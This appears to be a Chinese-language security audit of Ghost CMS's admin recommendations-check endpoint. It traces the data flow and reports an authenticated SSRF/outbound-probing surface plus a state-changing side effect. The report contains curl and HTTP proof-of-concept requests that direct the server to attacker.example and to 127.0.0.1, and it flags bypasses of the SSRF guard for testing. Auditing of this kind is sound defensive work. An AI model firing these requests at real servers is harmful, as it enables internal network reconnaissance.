# 接口审计报告

## 1. 审计入口
- 审计函数：`api.recommendations.check`
- 路由/URL：`POST /ghost/api/admin/recommendations/check`
- 文件位置：[routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):389
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求头 | `Authorization` | 管理 API 鉴权链 | `Ghost <jwt>` | 是 | 后台 token |
| Cookie | `ghost-admin-api-session` | session 鉴权 | Cookie | 是 | 后台会话 |
| JSON Body | `recommendations[0].url` | `UnsafeData(frame.data)` | URL | 是 | 核心外联输入 |

## 3. 数据流分析
1. 路由定义位于 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):389：
   `router.post('/recommendations/check', mw.authAdminApi, http(api.recommendations.check));`
2. 请求先经过 `mw.authAdminApi` 完成后台认证与授权。
3. endpoint 位于 [recommendations.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/recommendations.js):53，调用 `recommendations.controller.check(frame)`。
4. `RecommendationController.check` 位于 [recommendation-controller.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/recommendations/service/recommendation-controller.ts):69：
   - 从 `frame.data.recommendations[0].url` 提取 URL
   - 调用 `service.checkRecommendation(url)`
5. `RecommendationService.checkRecommendation(url)` 位于 [recommendation-service.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/recommendations/service/recommendation-service.ts):135。
6. 分支一：
   - 若该 URL 已存在于 repository
   - 则调用 `this._updateRecommendationMetadata(existing)`
   - `await this.repository.save(existing)`
   - 返回已有 recommendation
7. 分支二：
   - 若 URL 不存在
   - 调用 `recommendationMetadataService.fetch(url)`
   - 如果失败则返回最小化预览数据
   - 如果成功则返回抓取到的 title/excerpt/featuredImage/favicon/oneClickSubscribe
8. `RecommendationMetadataService.fetch(url)` 位于 [recommendation-metadata-service.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/recommendations/service/recommendation-metadata-service.ts):77：
   - 先请求 `members/api/site`
   - 再尝试根路径 `members/api/site`
   - 仍失败则走 `oembedService.fetchOembedDataFromUrl(url.toString(), 'mention')`
9. 这是一个明确的“后台预检接口”，其设计目标就是对用户给出的 URL 做服务端探测与元数据抓取。

## 4. 漏洞列表

### 漏洞 1: recommendation 预检接口是直接的后台 SSRF / 外联探测入口
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  该接口专门接受一个用户可控 `url` 并由服务端去抓取元数据。它会按固定逻辑请求：
  - `<target>/members/api/site`
  - `<origin>/members/api/site`
  - `oembed/bookmark/mention` 元数据路径
  因此它本质上就是一个后台 SSRF 面，虽然项目用 `request-external` 做了基础防护。
- 漏洞触发数据流：
  `POST /ghost/api/admin/recommendations/check` -> `RecommendationController.check()` -> `RecommendationService.checkRecommendation(url)` -> `RecommendationMetadataService.fetch(url)` -> `externalRequest.get(...)` / `oembedService.fetchOembedDataFromUrl(...)`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/recommendations/check HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
Content-Type: application/json

{
  "recommendations": [
    {
      "url": "https://attacker.example/"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"recommendations":[{"url":"https://attacker.example/"}]}' \
  https://example.com/ghost/api/admin/recommendations/check
```
开发环境半成品 PoC：
```bash
curl -s \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"recommendations":[{"url":"http://127.0.0.1:2368/"}]}' \
  https://example.com/ghost/api/admin/recommendations/check
```
- 影响：
  可被用于内网探测、元数据服务尝试访问、对外站点扫描和服务器出站行为观测。
- 利用前提：
  需要后台身份。
- 现有防护：
  `request-external` 阻止私网地址与重定向到私网。
- 绕过/失败原因分析：
  普通 SSRF 载荷在生产环境可能被拦截，但边界绕过与开发环境仍是重点。

### 漏洞 2: 已存在 recommendation 的 check 请求会刷新并覆盖元数据
- 结论：可能存在
- 漏洞等级：低
- 漏洞原理：
  当 URL 已存在时，`checkRecommendation` 不只是读取现状，而是会执行 `_updateRecommendationMetadata(existing)` 并 `repository.save(existing)`。这意味着一个“预览/检查”接口具备状态修改副作用，可能被反复调用来刷新外部元数据，造成非预期的数据漂移或对外请求放大。
- 漏洞触发数据流：
  `POST /recommendations/check` -> `checkRecommendation(url)` -> `repository.getByUrl(url)` 命中 -> `_updateRecommendationMetadata(existing)` -> `repository.save(existing)`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/recommendations/check HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
Content-Type: application/json

{
  "recommendations": [
    {
      "url": "https://existing-recommendation.example/"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"recommendations":[{"url":"https://existing-recommendation.example/"}]}' \
  https://example.com/ghost/api/admin/recommendations/check
```
- 影响：
  可反复触发状态更新与外联抓取，偏向业务副作用和资源消耗风险。
- 利用前提：
  目标 URL 对应 recommendation 已存在。
- 现有防护：
  无明显单独速率限制。
- 绕过/失败原因分析：
  如果外部站点稳定且无恶意变化，风险主要是副作用而非直接利用。

## 5. 待验证点
- 需要验证该接口是否有前端频繁轮询或重复点击场景，可能放大出站流量。
- 需要测试 `request-external` 在该接口场景下的 SSRF 边界绕过。
- 需要确认“check 会写库”是否符合产品预期；若不符合，应改为纯只读预览。

## 6. 结论
这是一个显式的后台 URL 探测与元数据抓取接口，属于高价值 SSRF 面。其最大特点是业务上“理所当然地出网”，因此需要重点依赖并验证 `request-external` 的防护强度，同时关注该接口的状态修改副作用。
